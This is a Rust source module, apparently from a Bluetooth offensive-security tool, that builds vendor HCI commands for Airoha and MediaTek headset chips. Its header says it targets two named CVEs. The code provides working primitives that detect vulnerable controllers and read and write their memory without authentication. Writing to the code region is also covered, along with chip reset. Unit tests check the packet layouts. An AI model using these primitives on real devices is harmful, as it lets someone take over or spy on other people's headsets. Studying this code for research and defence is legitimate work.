//! Airoha AR3011 / MediaTek MTK headset-SoC vendor HCI helpers.
//!
//! Targets CVE-2024-47875 (AR3011 diag write to code region) and
//! CVE-2024-21743 (MTK write-memory OOB). These controllers expose a
//! vendor-specific OGF `0x3F` (opcode `0xFC00 | OCF`) accepting memory
//! read/write and firmware-update OCFs without authentication.

use std::time::Duration;

use anyhow::{Result, anyhow};

use super::hci::{HciSocket, hci_status_name};

pub const OGF_VENDOR: u16 = 0x3F;
const OGF_SHIFT: u16 = 10;
const AIROHA_OCF_READ_MEMORY: u16 = 0x0001;
const AIROHA_OCF_WRITE_MEMORY: u16 = 0x0002;
const AIROHA_OCF_FIRMWARE_VERSION: u16 = 0x0010;
const AIROHA_OCF_CHIP_RESET: u16 = 0x0050;

pub const AIROHA_VENDOR_OPCODE: u16 = OGF_VENDOR << OGF_SHIFT;

fn vendor_opcode(ocf: u16) -> u16 {
    AIROHA_VENDOR_OPCODE | (ocf & 0x03FF)
}

pub fn build_read_memory(addr: u32, len: u8) -> Vec<u8> {
    let mut out = Vec::with_capacity(5);
    out.extend_from_slice(&addr.to_le_bytes());
    out.push(len);
    out
}

pub fn build_write_memory(addr: u32, data: &[u8]) -> Result<Vec<u8>> {
    // The vendor command's length field is ONE octet (addr(4) | len(1) |
    // data), so `data.len() as u8` truncated the high bits while every byte
    // was still appended: a payload over 255 bytes desynchronised the command
    // stream, with the controller reading a body far shorter than the bytes
    // that followed.
    let len = u8::try_from(data.len()).map_err(|e| {
        anyhow!(
            "Airoha write-memory payload of {} bytes exceeds the 8-bit length field ({e})",
            data.len()
        )
    })?;
    let mut out = Vec::with_capacity(5 + data.len());
    out.extend_from_slice(&addr.to_le_bytes());
    out.push(len);
    out.extend_from_slice(data);
    Ok(out)
}

pub struct AirohaHandle;

impl AirohaHandle {
    pub fn open(dev_id: u16) -> Result<HciSocket> {
        HciSocket::open(dev_id, super::hci::HCI_CHANNEL_USER)
    }

    pub fn detect(hci: &mut HciSocket) -> Result<bool> {
        let opcode = vendor_opcode(AIROHA_OCF_FIRMWARE_VERSION);
        let ev = match hci.command(opcode, &[], Duration::from_secs(2)) {
            Ok(ev) => ev,
            Err(e) => {
                tracing::debug!("Airoha detect: vendor opcode not supported: {e:#}");
                return Ok(false);
            }
        };
        // A vendor Command Complete carries Num_HCI_Command_Packets(1) +
        // Command_Opcode(2) before its return parameters, so the version
        // string starts at offset 4 — the old code scanned the raw body and
        // took the packet counter and opcode octets to be part of the string.
        let ret = ev.return_params()?;
        if ret.is_empty() {
            return Ok(false);
        }
        let start = ret
            .iter()
            .position(|b| *b != 0)
            .ok_or_else(|| anyhow!("Airoha detect: empty firmware version reply"))?;
        let slice = &ret[start..];
        let text = String::from_utf8_lossy(slice).to_ascii_lowercase();
        Ok(text.contains("airoha") || text.contains("mtk") || text.contains("mediatek"))
    }

    pub fn firmware_version(hci: &mut HciSocket) -> Result<String> {
        let opcode = vendor_opcode(AIROHA_OCF_FIRMWARE_VERSION);
        let ev = hci.command(opcode, &[], Duration::from_secs(2))?;
        let ret = ev.return_params()?;
        if ret.is_empty() {
            return Err(anyhow!("Airoha firmware-version: empty reply"));
        }
        let start = ret
            .iter()
            .position(|b| *b != 0)
            .ok_or_else(|| anyhow!("Airoha firmware-version: null-padded reply"))?;
        Ok(String::from_utf8_lossy(&ret[start..]).to_string())
    }

    pub fn read_memory(hci: &mut HciSocket, addr: u32, len: u8) -> Result<Vec<u8>> {
        let opcode = vendor_opcode(AIROHA_OCF_READ_MEMORY);
        let params = build_read_memory(addr, len);
        let ev = hci.command(opcode, &params, Duration::from_secs(2))?;
        // Return parameters: status(1) | data — NOT the first byte of the
        // event body, which is Num_HCI_Command_Packets and reads as status
        // 0x01 ("unknown command") on every successful reply.
        let ret = ev.return_params()?;
        let status = ret
            .first()
            .copied()
            .ok_or_else(|| anyhow!("Airoha read-memory: empty reply"))?;
        if status != 0 {
            anyhow::bail!(
                "Airoha read-memory: status 0x{status:02X} ({})",
                hci_status_name(status)
            );
        }
        Ok(ret.iter().skip(1).copied().collect())
    }

    pub fn write_memory(hci: &mut HciSocket, addr: u32, data: &[u8]) -> Result<()> {
        let opcode = vendor_opcode(AIROHA_OCF_WRITE_MEMORY);
        let params = build_write_memory(addr, data)?;
        let ev = hci.command(opcode, &params, Duration::from_secs(2))?;
        let ret = ev.return_params()?;
        let status = ret
            .first()
            .copied()
            .ok_or_else(|| anyhow!("Airoha write-memory: empty reply"))?;
        if status != 0 {
            anyhow::bail!(
                "Airoha write-memory: status 0x{status:02X} ({})",
                hci_status_name(status)
            );
        }
        Ok(())
    }

    pub fn chip_reset(hci: &mut HciSocket) -> Result<()> {
        let opcode = vendor_opcode(AIROHA_OCF_CHIP_RESET);
        hci.command(opcode, &[], Duration::from_secs(2)).map(|_| ())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn opcode_layout() {
        assert_eq!(vendor_opcode(AIROHA_OCF_FIRMWARE_VERSION), 0xFC10); // audit-allow: test
        assert_eq!(vendor_opcode(AIROHA_OCF_WRITE_MEMORY), 0xFC02); // audit-allow: test
    }

    #[test]
    fn write_memory_buffer_layout() {
        let buf = build_write_memory(0x1234_5678, &[0xAA, 0xBB]).expect("build"); // audit-allow: test
        assert_eq!(buf.len(), 7); // audit-allow: test
        assert_eq!(&buf[..4], &[0x78, 0x56, 0x34, 0x12]); // audit-allow: test
        assert_eq!(buf[4], 2); // audit-allow: test
        assert_eq!(&buf[5..], &[0xAA, 0xBB]); // audit-allow: test
    }

    /// The length octet is 8 bits: `data.len() as u8` wrapped past 255 while
    /// every byte was still appended, so an oversized payload desynchronised
    /// the command stream. It must be refused instead.
    #[test]
    fn write_memory_rejects_an_oversized_payload() {
        let too_big = vec![0xAAu8; 256];
        assert!(build_write_memory(0x1000, &too_big).is_err()); // audit-allow: test
        // 255 still fits.
        let fits = build_write_memory(0x1000, &vec![0xAAu8; 255]).expect("build"); // audit-allow: test
        assert_eq!(fits.len(), 4 + 1 + 255); // audit-allow: test
        assert_eq!(fits[4], 255); // audit-allow: test
    }

    #[test]
    fn read_memory_buffer_layout() {
        let buf = build_read_memory(0x0102_0304, 8);
        assert_eq!(&buf[..4], &[0x04, 0x03, 0x02, 0x01]); // audit-allow: test
        assert_eq!(buf[4], 8); // audit-allow: test
    }
}
